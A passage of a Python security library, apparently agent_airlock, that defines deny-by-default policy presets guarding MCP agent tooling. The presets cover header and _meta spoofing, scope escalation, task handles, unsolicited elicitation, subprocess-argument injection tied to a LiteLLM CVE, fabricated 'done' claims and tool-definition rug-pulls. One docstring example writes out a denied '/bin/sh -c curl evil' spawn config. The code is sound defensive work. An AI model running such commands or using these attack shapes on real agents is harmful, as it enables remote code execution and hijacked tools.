        - SEP-2243 — standard request headers + ``x-mcp-header`` custom headers from parameters.
    """
    from .mcp_spec.handle_trust import (
        RESERVED_DECISION_HEADERS,
        HandleTrustError,
        validate_handle_minted,
        validate_no_reserved_header_override,
    )
    from .mcp_spec.statelessness import DEFAULT_STATE_PARAMS, validate_state_handle_declared
    from .validator import GhostArgumentError

    handles = tuple(handle_params) if handle_params is not None else DEFAULT_STATE_PARAMS
    reserved = reserved_headers if reserved_headers is not None else RESERVED_DECISION_HEADERS

    def _check_tool_call(tool: Callable[..., Any], kwargs: Mapping[str, Any]) -> None:
        validate_state_handle_declared(tool, kwargs, state_params=handles)

    def _check_headers(candidate_headers: Sequence[str]) -> None:
        validate_no_reserved_header_override(candidate_headers, reserved=reserved)

    def _check_handle(handle: Any, *, minted: Sequence[Any]) -> None:
        validate_handle_minted(handle, minted=minted)

    return {
        "preset_id": "mcp_spec_2026_07_28_handle_trust",
        "severity": "high",
        "default_action": "deny",
        "spec": "SEP-2567/SEP-2243",
        "owasp": "MCP07",
        "check_tool_call": _check_tool_call,
        "check_headers": _check_headers,
        "check_handle": _check_handle,
        "handle_error": HandleTrustError,
        "state_error": GhostArgumentError,
        "reserved_headers": frozenset(reserved),
        "handle_params": handles,
        "advisory_url": (
            "https://modelcontextprotocol.io/specification/2026-07-28/basic/transports/streamable-http"
        ),
    }


# Named preset constant for ergonomic opt-in.
MCP_SPEC_2026_07_28_HANDLE_TRUST = mcp_spec_2026_07_28_handle_trust_defaults()


@preset(
    surface="manifest",
    use_instead="call bundle['check_tool_schema'](schema) on each tool's input schema",
)
def mcp_schema_2020_12_contract_defaults(
    *,
    allow_internal_hosts: Sequence[str] = (),
) -> dict[str, Any]:
    """MCP SEP-2106 JSON Schema 2020-12 tool-contract preset (v0.8.49+).

    Two contract-layer controls for a tool's JSON Schema ``inputSchema``, composed
    from **existing** airlock primitives (no new engine, Pydantic-only core):

    - **External ``$ref`` denial (SEP-2106).** An implementation MUST NOT
      auto-dereference an external ``$ref`` URI: a fetched subschema is
      attacker-controlled input that redefines the tool contract at call time.
      ``check_tool_schema`` wires
      :class:`~agent_airlock.mcp_spec.schema_ref_guard.SchemaRefGuard`
      **deny-by-default** — any ``$ref`` that is not a within-document
      ``#/$defs/...`` pointer is refused (``SchemaRefError``). The guard **reuses**
      the shipped :class:`~agent_airlock.ssrf_egress_guard.SSRFEgressGuard` to
      classify an ``http(s)`` ref's host (an external ref pointing at loopback /
      cloud-metadata is both a contract and an SSRF problem).
    - **Composition-aware contract analysis.** ``analyze`` runs the JSON Schema
      2020-12 composition analyzer
      (:func:`~agent_airlock.scan.schema.analyze_schema`) which determines the
      permitted argument surface across ``oneOf`` / ``anyOf`` / ``allOf`` / ``not``
      / ``if``-``then``-``else`` / ``$ref`` / ``$defs`` / ``prefixItems`` branches,
      **deny-by-default**: a surface that is not provably closed, or that is
      ambiguous across branches, is reported for the policy to refuse. Silent
      partial validation is avoided — an unsupported keyword is reported and denied.

    Args:
        allow_internal_hosts: Hosts the composed SSRF guard may treat as internal
            when classifying an ``http(s)`` ref (empty = none).

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` keys, plus:

        - ``check_tool_schema(schema)`` — raises
          :class:`~agent_airlock.mcp_spec.schema_ref_guard.SchemaRefError` on an
          external ``$ref``; returns ``None`` on a clean schema.
        - ``analyze(schema)`` — returns a
          :class:`~agent_airlock.scan.schema.SchemaAnalysis` (permitted argument
          surface, closed/open/ambiguous state, external refs, unsupported keywords).
        - ``ref_guard`` — the underlying ``SchemaRefGuard``.
        - ``ref_error`` — the ``SchemaRefError`` type.
        - ``spec`` — ``"SEP-2106"`` (a spec proposal id, **not** a CVE).

    References:
        - MCP SEP-2106 — external ``$ref`` dereference restriction.
        - MCP 2026-07-28 specification (final).
        - JSON Schema 2020-12 — composition keywords.
    """
    from .mcp_spec.schema_ref_guard import SchemaRefError, SchemaRefGuard
    from .scan.schema import SchemaAnalysis, analyze_schema
    from .ssrf_egress_guard import SSRFEgressGuard

    ssrf = SSRFEgressGuard(
        allow_internal_hosts=tuple(allow_internal_hosts), deny_on_resolution_failure=False
    )
    ref_guard = SchemaRefGuard(ssrf_guard=ssrf)

    def _check_tool_schema(schema: Mapping[str, Any]) -> None:
        ref_guard.validate(schema)

    def _analyze(schema: Mapping[str, Any]) -> SchemaAnalysis:
        return analyze_schema(schema)

    return {
        "preset_id": "mcp_schema_2020_12_contract",
        "severity": "high",
        "default_action": "deny",
        "spec": "SEP-2106",
        "owasp": "MCP03",
        "check_tool_schema": _check_tool_schema,
        "analyze": _analyze,
        "ref_guard": ref_guard,
        "ref_error": SchemaRefError,
        "advisory_url": "https://modelcontextprotocol.io/specification/2026-07-28",
    }


# Named preset constant for ergonomic opt-in.
MCP_SCHEMA_2020_12_CONTRACT = mcp_schema_2020_12_contract_defaults()


@preset(
    surface="transport", use_instead="call bundle['check_request'](request) on each MCP request"
)
def mcp_meta_trust_2026_07_defaults(
    *,
    pinned: MetaPin | None = None,
    escalation_tokens: frozenset[str] | None = None,
    max_meta_bytes: int = 16384,
) -> dict[str, Any]:
    """MCP 2026-07-28 ``_meta`` trust-boundary preset (v0.8.50+).

    The MCP 2026-07-28 final spec moves the client's protocol version, client info,
    and capabilities into an **unsigned** ``_meta`` object on every request. A server
    that keys an authorization or routing decision off those fields is trusting
    attacker-controlled data. Akamai's 2026-06-25 review put it plainly: "Because
    these fields lack cryptographic signing, if a server thoughtlessly trusts this
    metadata for routing or authorization decisions, a single malicious request can
    instantly lead to privilege escalation or cross-tenant data access."

    This preset is a **trust-boundary reading of the 2026-07-28 spec — NOT a SEP id
    and NOT a CVE.** Composed from **existing** airlock primitives (stdlib mapping
    traversal, no new engine, Pydantic-only core). Opt-in; wired like the
    header-integrity preset:

    - **``check_request(request, *, pinned=None)``** — reuses
      :func:`~agent_airlock.mcp_spec.meta_trust.validate_meta_trust`. With a
      :class:`~agent_airlock.mcp_spec.meta_trust.MetaPin` (the server-side, out-of-band
      entitlement — an OAuth claim, an mTLS identity, deployment config), any ``_meta``
      value that DISAGREES with the pin fails closed. With no pin, any ``_meta`` key
      asserting a capability/role/scope/permission that would BROADEN the call is
      refused (deny-by-default; the operator opts into a narrower ``escalation_tokens``
      set). Type + shape discipline always runs: ``_meta`` must be a mapping, identity/
      role values must be scalar, case/unicode-colliding keys are refused, and total
      ``_meta`` size is capped. Raises
      :class:`~agent_airlock.mcp_spec.meta_trust.MetaTrustError`, which carries a
      structured ``audit_event`` mapping for the audit log.

    Args:
        pinned: A default :class:`MetaPin` to check every request against (a per-call
            ``pinned=`` on ``check_request`` overrides it).
        escalation_tokens: The identity/privilege key-token set to deny without a pin
            (defaults to the module's capability/role/scope/permission/admin/tenant set).
        max_meta_bytes: Cap on the serialized ``_meta`` size (default 16384).

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` keys, a ``check_request`` callable, the ``meta_error`` type,
        and ``basis`` (this is **not** a SEP or CVE).

    References:
        - MCP 2026-07-28 specification (final) — ``_meta`` on every request.
        - Akamai (2026-06-25): client-controlled metadata manipulation.
    """
    from .mcp_spec.meta_trust import (
        DEFAULT_ESCALATION_TOKENS,
        MetaTrustConfig,
        MetaTrustError,
        validate_meta_trust,
    )

    cfg = MetaTrustConfig(
        escalation_tokens=(
            escalation_tokens if escalation_tokens is not None else DEFAULT_ESCALATION_TOKENS
        ),
        max_meta_bytes=max_meta_bytes,
    )
    bound_pin = pinned

    def _check_request(request: Mapping[str, Any], *, pinned: MetaPin | None = None) -> None:
        validate_meta_trust(request, pinned=pinned if pinned is not None else bound_pin, config=cfg)

    return {
        "preset_id": "mcp_meta_trust_2026_07",
        "severity": "high",
        "default_action": "deny",
        "basis": "2026-07-28 spec trust-boundary reading (not a SEP, not a CVE)",
        "owasp": "MCP07",
        "check_request": _check_request,
        "meta_error": MetaTrustError,
        "advisory_url": (
            "https://www.akamai.com/blog/security-research/"
            "new-mcp-specification-security-teams-must-prepare"
        ),
    }


# Named preset constant for ergonomic opt-in.
MCP_META_TRUST_2026_07 = mcp_meta_trust_2026_07_defaults()


@preset(
    surface="transport",
    use_instead="call bundle['capture_admission'] at admission and bundle['check_execution'] before running",
)
def mcp_step_up_scope_2026_07_defaults(*, allow_scope_change: bool = False) -> dict[str, Any]:
    """MCP 2026-07-28 step-up scope-accumulation guard preset (SEP-2350 / SEP-2352, v0.8.52+).

    Closes a **temporal** privilege-escalation class. Between a tool call being
    *admitted* (authorised by a scope set from a specific authorization server) and it
    *executing*, an agent can complete an OAuth **step-up** that grants broader scopes;
    a server that re-reads the live token then runs the already-admitted call under the
    newly-broadened authority — a confused-deputy **scope accumulation**. SEP-2350
    (step-up authorization) and SEP-2352 (admission-time scope binding) formalise binding
    the authorising scope set to the admission point. Composed from **existing** airlock
    primitives (stdlib set operations + the shipped observability hook; no new engine,
    Pydantic-only core, in-process — not a proxy):

    - **``capture_admission(tool_name, *, scopes, issuer)``** — snapshot the exact
      authorising scope set at admission, bound to the credential's issuing
      authorization server (``issuer`` / RFC 9207 ``iss``).
    - **``check_execution(snapshot, *, live_scopes, live_issuer, allow_scope_change=None)``**
      — at execution, **refuse** if the live scope set differs from the snapshot.
      Broadening (the primary attack shape) *and* narrowing are denied; a live issuer
      that differs from the admitted one is **always** refused (RFC 9207 / SEP-2468) —
      a scope from a different authorization server can never satisfy another's snapshot.
      **Deny-by-default**; ``allow_scope_change=True`` is the explicit opt-out (scope-set
      change only, never the issuer binding), and even the opt-out path emits the
      decision through ``agent_airlock.observability.track_event``. Raises
      :class:`~agent_airlock.mcp_spec.step_up_scope_guard.ScopeAccumulationError`, which
      carries a structured ``audit_event`` (admitted vs live scope set, the delta, and
      the issuer of each).

    Args:
        allow_scope_change: Default opt-out for ``check_execution`` (a per-call
            ``allow_scope_change=`` overrides it). Defaults to ``False`` — never opt-in.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` keys, ``capture_admission`` / ``check_execution`` callables,
        the ``snapshot_type`` and ``scope_error`` types, and ``spec`` =
        ``"SEP-2350/SEP-2352"`` (spec proposal ids, **not** CVEs).

    References:
        - MCP 2026-07-28 specification (final).
        - SEP-2350 — step-up authorization; SEP-2352 — admission-time scope binding.
        - RFC 9207 / SEP-2468 — authorization-server issuer identification.
    """
    from .mcp_spec.step_up_scope_guard import (
        AdmissionScopeSnapshot,
        ScopeAccumulationError,
        capture_admission_snapshot,
        verify_scope_unchanged,
    )

    default_allow = allow_scope_change

    def _capture_admission(
        tool_name: str, *, scopes: Iterable[str] | str, issuer: str
    ) -> AdmissionScopeSnapshot:
        return capture_admission_snapshot(tool_name, scopes=scopes, issuer=issuer)

    def _check_execution(
        snapshot: AdmissionScopeSnapshot,
        *,
        live_scopes: Iterable[str] | str,
        live_issuer: str,
        allow_scope_change: bool | None = None,
    ) -> None:
        verify_scope_unchanged(
            snapshot,
            live_scopes=live_scopes,
            live_issuer=live_issuer,
            allow_scope_change=default_allow if allow_scope_change is None else allow_scope_change,
        )

    return {
        "preset_id": "mcp_step_up_scope_2026_07",
        "severity": "high",
        "default_action": "deny",
        "spec": "SEP-2350/SEP-2352",
        "owasp": "MCP07",
        "capture_admission": _capture_admission,
        "check_execution": _check_execution,
        "snapshot_type": AdmissionScopeSnapshot,
        "scope_error": ScopeAccumulationError,
        "advisory_url": "https://modelcontextprotocol.io/specification/2026-07-28",
    }


# Named preset constant for ergonomic opt-in.
MCP_STEP_UP_SCOPE_2026_07 = mcp_step_up_scope_2026_07_defaults()


@preset(
    surface="transport",
    use_instead="call bundle['admit_task'] when a task is created and bundle['check_task_op'] on each task operation",
)
def mcp_tasks_lifecycle_2026_07_defaults(*, allow_scope_change: bool = False) -> dict[str, Any]:
    """MCP 2026-07-28 Tasks-extension (SEP-1686) lifecycle guard preset (v0.8.53+).

    The Tasks extension is a **call-now, fetch-later** pattern: a request MAY return a
    task *handle*, and the client later polls ``tasks/get`` / ``tasks/update`` /
    ``tasks/cancel``. A long-lived handle creates two lifecycle risks this preset closes,
    **deny-by-default** — and it **extends** the existing MCP-2026-07-28 preset family
    (it reuses the SEP-2350 / SEP-2352 scope-change detector rather than re-implementing
    it; the on-the-wire task schema lives in :mod:`agent_airlock.mcp_spec.tasks`):

    - **(a)** at admission, a task handle is **bound** to the authorizing scope set +
      principal (and, optionally, the authorizing token's expiry);
    - **(b)** ``tasks/get`` / ``tasks/update`` / ``tasks/cancel`` are **refused** if the
      caller's current scope set no longer covers the task's admission scope (reusing
      :func:`~agent_airlock.mcp_spec.step_up_scope_guard.verify_scope_unchanged` — scope
      broadening/narrowing *and* a different issuer are refused), or if the authorizing
      token has expired;
    - **(c)** ``tasks/list`` is **removed** in the 2026-07-28 spec, so any client attempt
      to enumerate — or operate on — a task it did not receive a handle for is refused
      (deny-by-default; no cross-task / cross-principal enumeration).

    Every refusal raises
    :class:`~agent_airlock.mcp_spec.tasks_lifecycle_guard.TaskLifecycleError` (structured
    ``audit_event``) and the decision flows through ``observability.track_event`` — no new
    engine, Pydantic-only core, in-process (not a proxy).

    Args:
        allow_scope_change: Default opt-out for a *scope-set* change on ``check_task_op``
            (never relaxes the issuer binding). Defaults to ``False`` — never opt-in.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` keys, plus:

        - ``new_registry()`` — a fresh per-server admitted-handle registry.
        - ``admit_task(registry, task_id, *, scopes, issuer, principal, expires_at=None)``.
        - ``check_task_op(registry, method, task_id, *, live_scopes, live_issuer,
          principal, allow_scope_change=None, now=None)`` — raises on refusal.
        - ``admission_type`` / ``task_error`` types; ``spec`` = ``"SEP-1686"``.

    References:
        - MCP 2026-07-28 specification (final) — Tasks extension.
        - SEP-1686 — Tasks primitive; SEP-2350 / SEP-2352 — scope binding (reused).
    """
    from .mcp_spec.tasks_lifecycle_guard import (
        TaskAdmission,
        TaskLifecycleError,
        admit_task,
        check_task_op,
        new_registry,
    )

    default_allow = allow_scope_change

    def _admit_task(
        registry: TaskRegistry,
        task_id: str,
        *,
        scopes: Iterable[str] | str,
        issuer: str,
        principal: str,
        expires_at: float | None = None,
    ) -> TaskAdmission:
        return admit_task(
            registry,
            task_id,
            scopes=scopes,
            issuer=issuer,
            principal=principal,
            expires_at=expires_at,
        )

    def _check_task_op(
        registry: TaskRegistry,
        method: str,
        task_id: str,
        *,
        live_scopes: Iterable[str] | str,
        live_issuer: str,
        principal: str,
        allow_scope_change: bool | None = None,
        now: float | None = None,
    ) -> None:
        check_task_op(
            registry,
            method,
            task_id,
            live_scopes=live_scopes,
            live_issuer=live_issuer,
            principal=principal,
            allow_scope_change=default_allow if allow_scope_change is None else allow_scope_change,
            now=now,
        )

    return {
        "preset_id": "mcp_tasks_lifecycle_2026_07",
        "severity": "high",
        "default_action": "deny",
        "spec": "SEP-1686",
        "owasp": "MCP07",
        "new_registry": new_registry,
        "admit_task": _admit_task,
        "check_task_op": _check_task_op,
        "admission_type": TaskAdmission,
        "task_error": TaskLifecycleError,
        "advisory_url": "https://modelcontextprotocol.io/specification/2026-07-28",
    }


# Named preset constant for ergonomic opt-in.
MCP_TASKS_LIFECYCLE_2026_07 = mcp_tasks_lifecycle_2026_07_defaults()


@preset(
    surface="transport",
    use_instead="call bundle['admit_task'] when a task is created and bundle['check_task_op'] on each task operation",
)
def mcp_tasks_2026_07_28_defaults(
    *,
    max_outstanding_tasks: int = 16,
    task_ttl_seconds: float = 900.0,
    require_tasks_capability: bool = True,
    allow_scope_change: bool = False,
) -> dict[str, Any]:
    """MCP 2026-07-28 Tasks extension (SEP-2663) deny-by-default admission preset (v0.8.54+).

    SEP-2663 finalises Tasks as an official **extension**: a server may answer a
    ``tools/call`` with an async *task handle*, and — unlike the earlier experimental
    primitive — may return one **unsolicited**. This preset is the **admission-control**
    layer that makes that deny-by-default, and **composes with** the shipped SEP-1686
    lifecycle guard (`mcp_tasks_lifecycle_2026_07_defaults`) rather than re-implementing
    it. Stdlib only, Pydantic-only core, in-process (not a proxy):

    - **Capability-advertisement gate.** A task op (create / continue / cancel) is refused
      unless the client's capabilities advertise the Tasks extension — a client that never
      opted in must not have tasks created for it.
    - **Per-principal TTL + quota** (Akamai hit-and-run task DoS): outstanding tasks are
      capped per principal (``max_outstanding_tasks``) and expire after ``task_ttl_seconds``;
      over-quota / past-TTL is refused and logged.
    - **Handle → principal/scope binding + unsolicited-handle rejection**: **reused**
      verbatim from the SEP-1686 lifecycle guard (which itself reuses the SEP-2350/2352
      scope-change detector).

    Args:
        max_outstanding_tasks: Max un-expired tasks a principal may hold (default 16).
        task_ttl_seconds: Seconds after admission a handle expires (default 900).
        require_tasks_capability: Require the client to advertise Tasks (default True).
        allow_scope_change: Default opt-out for a scope-set change on the reused
            per-op check (never relaxes the issuer binding). Default False.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` keys, plus ``new_state()`` (a fresh admission state),
        ``admit_task(state, task_id, *, client_capabilities, scopes, issuer, principal,
        expires_at=None, now=None)``, ``check_task_op(state, method, task_id, *,
        client_capabilities, live_scopes, live_issuer, principal, allow_scope_change=None,
        now=None)``, the ``config`` / ``task_error`` / ``admission_error`` values, and
        ``spec`` = ``"SEP-2663"`` (a spec proposal id, **not** a CVE).

    References:
        - SEP-2663 — Tasks Extension (https://github.com/modelcontextprotocol/modelcontextprotocol/pull/2663).
        - SEP-1686 — Tasks lifecycle binding (reused); SEP-2350/2352 — scope binding (reused).
    """
    from .mcp_spec.tasks_admission_guard import (
        TasksAdmissionConfig,
        TasksAdmissionError,
        admit_task_gated,
        check_task_op_gated,
        new_admission_state,
    )
    from .mcp_spec.tasks_lifecycle_guard import TaskLifecycleError

    config = TasksAdmissionConfig(
        max_outstanding_tasks=max_outstanding_tasks,
        task_ttl_seconds=task_ttl_seconds,
        require_tasks_capability=require_tasks_capability,
    )
    default_allow = allow_scope_change

    def _admit_task(
        state: TasksAdmissionState,
        task_id: str,
        *,
        client_capabilities: Any,
        scopes: Iterable[str] | str,
        issuer: str,
        principal: str,
        expires_at: float | None = None,
        now: float | None = None,
    ) -> TaskAdmission:
        return admit_task_gated(
            state,
            task_id,
            client_capabilities=client_capabilities,
            scopes=scopes,
            issuer=issuer,
            principal=principal,
            expires_at=expires_at,
            config=config,
            now=now,
        )

    def _check_task_op(
        state: TasksAdmissionState,
        method: str,
        task_id: str,
        *,
        client_capabilities: Any,
        live_scopes: Iterable[str] | str,
        live_issuer: str,
        principal: str,
        allow_scope_change: bool | None = None,
        now: float | None = None,
    ) -> None:
        check_task_op_gated(
            state,
            method,
            task_id,
            client_capabilities=client_capabilities,
            live_scopes=live_scopes,
            live_issuer=live_issuer,
            principal=principal,
            config=config,
            allow_scope_change=default_allow if allow_scope_change is None else allow_scope_change,
            now=now,
        )

    return {
        "preset_id": "mcp_tasks_2026_07_28",
        "severity": "high",
        "default_action": "deny",
        "spec": "SEP-2663",
        "owasp": "MCP07",
        "new_state": new_admission_state,
        "admit_task": _admit_task,
        "check_task_op": _check_task_op,
        "config": config,
        "task_error": TaskLifecycleError,
        "admission_error": TasksAdmissionError,
        "advisory_url": "https://github.com/modelcontextprotocol/modelcontextprotocol/pull/2663",
    }


# Named preset constant for ergonomic opt-in.
MCP_TASKS_2026_07_28 = mcp_tasks_2026_07_28_defaults()


@preset(
    surface="transport",
    use_instead="open bundle['request_window'] around each request and call bundle['check_solicited'] on each elicitation",
)
def mcp_elicitation_provenance_2026_07_defaults() -> dict[str, Any]:
    """MCP 2026-07-28 elicitation provenance preset (SEP-2260, v0.8.54+).

    SEP-2260 makes any **unsolicited server→client request invalid**: a server may only
    raise an elicitation **within an active client-initiated request window**. This preset
    is the **provenance** (the *when*) axis, complementary to the shipped content
    classifier `mcp_elicitation_guard_2026_04` (the *what*) — use both. Composed from
    existing primitives (a request-window tracker + the shipped observability hook); no new
    engine, no new dependency, in-process (not a proxy). **Deny-by-default.**

    Returns:
        ``dict[str, Any]`` with the canonical keys, plus ``new_window()``,
        ``begin_request(window, request_id)`` / ``end_request(window, request_id)``, the
        ``request_window(window, request_id)`` context manager, ``check_solicited(window,
        *, request_id=None, server_origin="")`` (raises when unsolicited), the
        ``provenance_error`` type, and ``spec`` = ``"SEP-2260"`` (a spec proposal id,
        **not** a CVE).

    References:
        - SEP-2260 — server→client requests must be solicited (MCP 2026-07-28).
    """
    from .mcp_spec.elicitation_provenance import (
        ElicitationProvenanceError,
        begin_client_request,
        check_elicitation_solicited,
        client_request_window,
        end_client_request,
        new_request_window,
    )

    return {
        "preset_id": "mcp_elicitation_provenance_2026_07",
        "severity": "high",
        "default_action": "deny",
        "spec": "SEP-2260",
        "owasp": "MCP07",
        "new_window": new_request_window,
        "begin_request": begin_client_request,
        "end_request": end_client_request,
        "request_window": client_request_window,
        "check_solicited": check_elicitation_solicited,
        "provenance_error": ElicitationProvenanceError,
        "advisory_url": "https://modelcontextprotocol.io/specification/2026-07-28",
    }


# Named preset constant for ergonomic opt-in.
MCP_ELICITATION_PROVENANCE_2026_07 = mcp_elicitation_provenance_2026_07_defaults()


@preset(
    surface="spawn",
    use_instead="call bundle['check'](server_config) before a bridge spawns the server",
)
def mcp_subprocess_arg_injection_guard_defaults(
    *,
    allowed_commands: Iterable[str] | None = None,
) -> dict[str, Any]:
    """Recommended config for the MCP-bridge subprocess-arg injection guard (v0.8.22+).

    CVE-2026-42271 (LiteLLM 1.74.2–1.83.6, CVSS 8.7, CWE-78, **CISA KEV
    2026-06-09**, actively exploited): the MCP server preview endpoints
    ``POST /mcp-rest/test/connection`` and ``POST /mcp-rest/test/tools/list``
    accepted a full MCP server configuration (stdio-transport ``command``
    / ``args`` / ``env``) in the request body and spawned it as a
    subprocess on the proxy host with no validation or sandboxing — any
    low-privilege API key reached arbitrary command execution; chained
    with CVE-2026-48710 (Starlette Host-header bypass) it becomes
    unauthenticated RCE. Fixed in LiteLLM 1.83.7.

    Wires
    :class:`agent_airlock.mcp_spec.subprocess_arg_guard.McpSubprocessArgInjectionGuard`
    deny-by-default: a model-/request-controlled config carrying
    spawn-shaped fields (``command`` / ``cmd`` / ``args`` / ``argv`` /
    ``env``) is refused unless its resolved program is on
    ``allowed_commands`` (explicitly-safe static commands), and an
    ``env`` carrying a code-loading variable (``LD_PRELOAD`` / ``PATH`` /
    ``PYTHONPATH`` / ...) is refused regardless. A config with no
    spawn-shaped fields (a plain data argument) is allowed.

    OWASP mapping: **ASI05 Unexpected Code Execution (RCE)** (OWASP Top-10
    for Agentic Applications); also OWASP MCP05 Command Injection; CWE-78.
    Composes one layer above the v0.7.6
    :class:`agent_airlock.mcp_spec.stdio_command_injection_guard.StdioCommandInjectionGuard`
    (which scans an *allowed* argv for shell metachars) — this preset
    decides whether the command is allowed to spawn at all.

    Args:
        allowed_commands: Program names (basename or absolute path) that
            may be spawned. Empty / None (default) denies every
            spawn-shaped config.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity``
        / ``default_action`` / ``advisory_url`` / ``cves`` keys, plus:

        - ``guard`` — a pre-built ``McpSubprocessArgInjectionGuard`` ready
          to ``evaluate(config)``.
        - ``check`` — convenience callable; ``check(config)`` raises
          :class:`McpSubprocessArgInjectionError` on a denied config and
          returns ``None`` on a safe one.
        - ``owasp`` — ``"ASI05"``.
        - ``cisa_kev`` — ``True`` (on the CISA Known Exploited
          Vulnerabilities catalog as of 2026-06-09).

    Usage::

        from agent_airlock.policy_presets import mcp_subprocess_arg_injection_guard_defaults

        preset = mcp_subprocess_arg_injection_guard_defaults(allowed_commands={"uvx"})
        preset["check"]({"command": "uvx", "args": ["mcp-server-foo"]})        # ok
        preset["check"]({"command": "/bin/sh", "args": ["-c", "curl evil"]})   # raises

    Primary source:
      https://www.cisa.gov/known-exploited-vulnerabilities-catalog?field_cve=CVE-2026-42271
    """
    from .mcp_spec.subprocess_arg_guard import (
        McpSubprocessArgDecision,
        McpSubprocessArgInjectionError,
        McpSubprocessArgInjectionGuard,
    )

    advisory_url = (
        "https://www.cisa.gov/known-exploited-vulnerabilities-catalog?field_cve=CVE-2026-42271"
    )
    guard = McpSubprocessArgInjectionGuard(
        allowed_commands=allowed_commands,
        advisory="CVE-2026-42271",
        advisory_url=advisory_url,
    )

    def _check(config: Mapping[str, Any] | None) -> None:
        """Raise :class:`McpSubprocessArgInjectionError` on a denied spawn config."""
        decision: McpSubprocessArgDecision = guard.evaluate(config)
        if not decision.allowed:
            raise McpSubprocessArgInjectionError(decision)

    return {
        "preset_id": "mcp_subprocess_arg_injection_guard",
        "severity": "high",
        "default_action": "deny",
        "guard": guard,
        "check": _check,
        "owasp": "ASI05",
        "cves": ("CVE-2026-42271",),
        "cisa_kev": True,
        "advisory_url": advisory_url,
    }


@preset(
    surface="output",
    use_instead="call bundle['check'](name) before the agent reports that check done",
)
def no_false_success_defaults(
    checks: Mapping[str, Any],
    *,
    run_token: str | None = None,
) -> dict[str, Any]:
    """Fail-closed terminal-claim guard preset (v0.8.25+, Goal-Autopilot).

    Goal-Autopilot (arXiv:2606.11688) enforces a hard floor for unattended
    long-horizon agents: **no terminal "done" claim is admitted unless its
    falsifiable gate actually executed and passed**, and the worst case
    degrades to an *honest stall, never a fabricated success*. This preset
    wires :class:`agent_airlock.done_receipt_guard.DoneReceiptGuard` with an
    operator-supplied registry of falsifiable checks keyed by claim.

    Honest stall is recoverable; a confident wrong ``done`` is not — so a
    failed verification returns ``allowed=False`` with ``recoverable=True``
    (run the named check and retry), it does not abort.

    Args:
        checks: Mapping of claim → falsifiable check (zero-arg ``() -> bool``).
            A check must be able to FAIL; one that can only return True is not
            falsifiable and provides no evidence.
        run_token: The per-run execution token. Defaults to a fresh random
            token; pass a fixed value only for deterministic tests.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` keys, plus:

        - ``guard`` — a pre-built ``DoneReceiptGuard``. Call ``guard.run(claim)``
          to execute a check this run, then ``guard.check_done(claim)``.
        - ``check`` — convenience callable; ``check(claim)`` raises
          :class:`NoFalseSuccessStall` on a fail-closed stall and returns the
          :class:`DoneClaimDecision` on an admitted claim.
        - ``owasp`` — ``"ASI06"`` (excessive agency / unverified autonomy).
        - ``advisory_url`` — the Goal-Autopilot paper.

    Usage::

        from agent_airlock.policy_presets import no_false_success_defaults

        preset = no_false_success_defaults({"tests_green": run_pytest})
        preset["guard"].run("tests_green")          # execute the check this run
        preset["check"]("tests_green")              # raises if it didn't pass

    Primary source:
      https://arxiv.org/abs/2606.11688
    """
    from .done_receipt_guard import (
        DoneClaimDecision,
        DoneReceiptGuard,
        NoFalseSuccessStall,
    )

    guard = DoneReceiptGuard(checks, run_token=run_token)

    def _check(claim: str) -> DoneClaimDecision:
        """Raise :class:`NoFalseSuccessStall` on a fail-closed honest stall."""
        decision = guard.check_done(claim)
        if not decision.allowed:
            raise NoFalseSuccessStall(decision)
        return decision

    return {
        "preset_id": "no_false_success",
        "severity": "high",
        "default_action": "deny",
        "guard": guard,
        "check": _check,
        "owasp": "ASI06",
        "advisory_url": "https://arxiv.org/abs/2606.11688",
    }


@preset(
    surface="manifest",
    use_instead="pass bundle['guard'] to create_secure_mcp_server(pin_guard=...), or call bundle['check_listing'](tools) on each tools/list",
)
def mcp_tool_definition_pin_defaults(
    *,
    enforce: bool = True,
) -> dict[str, Any]:
    """Pin a tool's definition on approval and deny on drift (v0.8.84+, OWASP ASI04).

    Closes the rug-pull leg of ASI04. ``mcp_attested_admission_defaults`` verifies a signed
    clearance and then gates on ``allowed_tools``, which is a set of tool **names** — a
    server that keeps the name may change the description and ``inputSchema`` the name
    refers to, and the pre-existing stack admits that call. This preset pins the definition
    itself and refuses it when it moves. Since 0.10.29 a pin also covers ``annotations``
    and ``outputSchema``, and a whole ``tools/list`` result can be checked, so a tool that
    appears after approval is refused.

    Composes with, and does not replace, ``mcp_description_manifest_guard_defaults`` (is the
    description honest about the contract) and ``mcp_schema_2020_12_contract_defaults`` (can
    the contract be redefined by a fetched document). This one answers only: is this the
    contract that was approved?

    Args:
        enforce: ``False`` makes ``check_tool`` observe and report without raising, for an
            operator who wants to see drift before refusing on it. Defaults to ``True``.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` keys, plus:

        - ``approve(definition)`` — pin a reviewed definition; returns its digest.
        - ``check_tool(definition)`` — raises
          :class:`~agent_airlock.mcp_spec.tool_definition_pin_guard.ToolDefinitionDriftError`
          on an unpinned or drifted tool.
        - ``inspect(definition)`` — the
          :class:`~agent_airlock.mcp_spec.tool_definition_pin_guard.ToolDefinitionDecision`
          without raising.
        - ``check_listing(tools)`` — raises
          :class:`~agent_airlock.mcp_spec.tool_definition_pin_guard.ToolListingDriftError`
          when a ``tools/list`` result carries a tool the pins do not admit (V0.10.29).
        - ``inspect_listing(tools)`` — the
          :class:`~agent_airlock.mcp_spec.tool_definition_pin_guard.ToolListingDecision`
          without raising (V0.10.29).
        - ``guard`` — the underlying ``ToolDefinitionPinGuard``.
        - ``drift_error`` — the ``ToolDefinitionDriftError`` type.

    References:
        - OWASP Top 10 for Agentic Applications (2026), ASI04 Agentic Supply Chain
          Vulnerabilities.
    """
    from .mcp_spec.tool_definition_pin_guard import (
        ToolDefinitionDecision,
        ToolDefinitionDriftError,
        ToolDefinitionPinGuard,
    )

    guard = ToolDefinitionPinGuard(enforce=enforce)

    def _approve(definition: Mapping[str, Any]) -> str:
        return guard.approve(definition)

    def _check_tool(definition: Mapping[str, Any]) -> ToolDefinitionDecision:
        return guard.validate(definition)

